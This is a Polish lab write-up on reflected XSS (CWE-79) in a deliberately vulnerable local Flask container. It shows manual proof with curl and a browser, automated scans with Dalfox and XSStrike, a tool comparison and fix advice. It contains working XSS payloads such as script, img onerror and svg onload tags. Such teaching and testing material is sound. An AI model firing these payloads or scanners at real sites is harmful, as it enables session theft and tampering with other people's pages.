# Zadanie 8.0 — Reflected XSS na serwerze Flask (CWE-79)

> **Cel:** wykazać reflected XSS w prostym serwerze Flask, który wstawia
> dane użytkownika wprost do HTML bez kodowania; potwierdzić manualnie,
> a następnie automatycznie **Dalfoxem** i **XSStrike** i porównać narzędzia.

| | |
|---|---|
| **Aplikacja** | `docker.io/mazurkatarzyna/xss-example-server-0` → `http://127.0.0.1:9900` |
| **Podatny parametr** | `q` (GET, formularz „Wyszukiwarka") |
| **Typ** | Reflected XSS (CWE-79), kontekst `inHTML` |

## a) Uruchomienie
```bash
sudo docker run -d -p 9900:9900 --name xss0 docker.io/mazurkatarzyna/xss-example-server-0
```
Strona: formularz `GET /` z polem `name="q"`, a zapytanie jest **odbijane**
w `<div class="value">...</div>`.

## b) Test manualny — potwierdzenie podatności
Odbicie bez kodowania (`curl`):
```bash
curl -s "http://127.0.0.1:9900/?q=<script>alert(document.domain)</script>" | grep -i script
# <div class="value"><script>alert(document.domain)</script></div>   <-- surowy tag, brak &lt;
```
W przeglądarce:
```
http://127.0.0.1:9900/?q=<script>alert(document.domain)</script>
```
→ wyskakuje `alert` z `127.0.0.1` — **JavaScript się wykonuje** (tu nawet surowy
`<script>`, bo wstawiany jest statycznie do HTML, nie przez `innerHTML`).

![alert(document.domain) w przeglądarce](screeny/01_alert_browser.png)

> Pewniejszy payload (działa też gdy `<script>` nie odpala):
> `?q=<img src=x onerror=alert(document.domain)>`

## c) Dalfox — skan automatyczny
```bash
sudo snap install dalfox
dalfox url "http://127.0.0.1:9900/?q=FUZZ"
```
Wynik:
```
[INF] found reflected 1 params  -> q
[WRN] XSS found 1 XSS
[POC][V][GET][inHTML] http://127.0.0.1:9900/?q=<svg onload=alert(1) class=...>
  Payload: <svg onload=alert(1) ...>
  Confidence: high
```
Dalfox wskazuje **`q`** jako podatny, POC = `<svg onload=alert(1)>`.

![Dalfox — POC, param q, confidence high](screeny/02_dalfox.png)

## d) XSStrike — skan automatyczny + porównanie
Instalacja (venv, bo pip „externally-managed"):
```bash
sudo apt install -y python3.11-venv
git clone https://github.com/s0md3v/XSStrike.git ~/XSStrike
cd ~/XSStrike && python3 -m venv venv && ./venv/bin/pip install -r requirements.txt
./venv/bin/python xsstrike.py -u "http://127.0.0.1:9900/?q=test"
```
Wynik:
```
[!] Testing parameter: q
[!] Reflections found: 1
[!] Payloads generated: 3072
[+] Payload: <a ... onMouseOver=confirm()>v3dm0s   [Efficiency: 100]
[+] Payload: <details ontoggle=confirm()> ...      [Efficiency: 100]
... (wiele payloadów Efficiency 100)
```
XSStrike również potwierdza XSS w parametrze `q`, z payloadami o skuteczności 100%.

![XSStrike — reflections found, payloady Efficiency 100](screeny/03_xsstrike.png)

### Porównanie narzędzi
| | Dalfox | XSStrike |
|---|--------|----------|
| Wykrył podatność | ✅ tak | ✅ tak |
| Podatny parametr | `q` | `q` |
| Czas / tempo | bardzo szybki (~0.16 s) | wolniej, generuje tysiące payloadów |
| Styl POC | 1 zwięzły POC (`<svg onload>`) | wiele wariantów (obfuskacja, event-handlery) |
| Interaktywność | nie, od razu wynik | pyta „continue scanning? [y/N]" |

**Wniosek:** oba narzędzia wykrywają tę samą podatność. Dalfox jest szybszy i
daje jeden czytelny POC — dobry do szybkiej weryfikacji. XSStrike generuje
mnóstwo zaciemnionych payloadów (przydatne przy filtrach/WAF), ale jest
wolniejszy i bardziej „gadatliwy".

## Na czym polega błąd
Serwer wstawia wartość parametru `q` **bezpośrednio do HTML** bez sanityzacji
ani kodowania wyjścia (output encoding). Dowolny tag/skrypt podany przez
użytkownika staje się częścią strony i wykonuje się w przeglądarce ofiary.

## Jak naprawić
- **Kodowanie wyjścia** zależne od kontekstu (HTML-escape `< > " ' &`); w Flasku
  używać autoescapingu Jinja2 (`{{ q }}`) zamiast ręcznego sklejania HTML.
- Walidacja/filtrowanie wejścia, `Content-Security-Policy` jako druga linia obrony.
- Nie budować HTML przez konkatenację stringów z danymi użytkownika.
